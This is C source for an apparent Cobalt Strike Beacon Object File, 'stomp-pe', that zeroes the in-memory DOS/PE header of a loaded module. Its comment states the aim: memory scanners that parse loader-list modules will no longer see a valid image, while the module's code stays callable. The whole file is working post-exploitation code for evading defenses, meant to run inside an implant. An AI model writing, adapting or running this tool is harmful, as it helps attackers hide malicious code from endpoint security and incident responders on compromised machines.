/*
 * bof-stomp-pe <module> [bytes]
 *
 * Zero the DOS/PE header of a module already loaded in the current process.
 * Memory scanners that walk the PEB loader list and then parse the MZ/PE
 * headers will no longer see a valid image.  The module stays mapped and its
 * code remains callable; only the header page is destroyed.
 *
 * This is one-way for the lifetime of the process: unload/exception handling
 * for that module may be affected.  Default is the first 0x1000 bytes.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

void go(char *args, int alen)
{
    datap parser;
    char *modname = "";
    int mlen = 0;
    int bytes = 0x1000;
    HMODULE mod;
    DWORD old = 0;
    unsigned char *base;

    BeaconDataParse(&parser, args, alen);
    modname = BeaconDataExtract(&parser, &mlen);
    {
        char *bp = BeaconDataExtract(&parser, &mlen);
        if (bp && bp[0]) bytes = bof_atoi(bp);
    }
    if (!modname || !modname[0]) {
        BeaconPrintf(CALLBACK_ERROR, "usage: stomp-pe <module> [bytes]\n");
        return;
    }
    if (bytes <= 0 || bytes > 0x10000) bytes = 0x1000;

    mod = KERNEL32$GetModuleHandleA(modname);
    if (!mod) {
        bof_error_win32("GetModuleHandle", KERNEL32$GetLastError(),
                        "the module is not loaded in this process");
        bof_error_context("module", modname);
        return;
    }
    base = (unsigned char *)mod;

    if (!KERNEL32$VirtualProtect(base, (SIZE_T)bytes, PAGE_READWRITE, &old)) {
        bof_error_win32("VirtualProtect", KERNEL32$GetLastError(),
                        "cannot make the header writable");
        bof_error_context("module", modname);
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
                 "================ PE header stomp ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] module: %s at %p\n", modname, base);
    bof_memzero(base, (unsigned int)bytes);
    KERNEL32$VirtualProtect(base, (SIZE_T)bytes, old, &old);
    KERNEL32$FlushInstructionCache(KERNEL32$GetCurrentProcess(), base, (SIZE_T)bytes);

    BeaconPrintf(CALLBACK_OUTPUT,
                 "[+] zeroed %d byte(s); MZ/PE headers are no longer present\n",
                 bytes);
    BeaconPrintf(CALLBACK_OUTPUT,
                 "[*] the module remains mapped and executable\n");
}
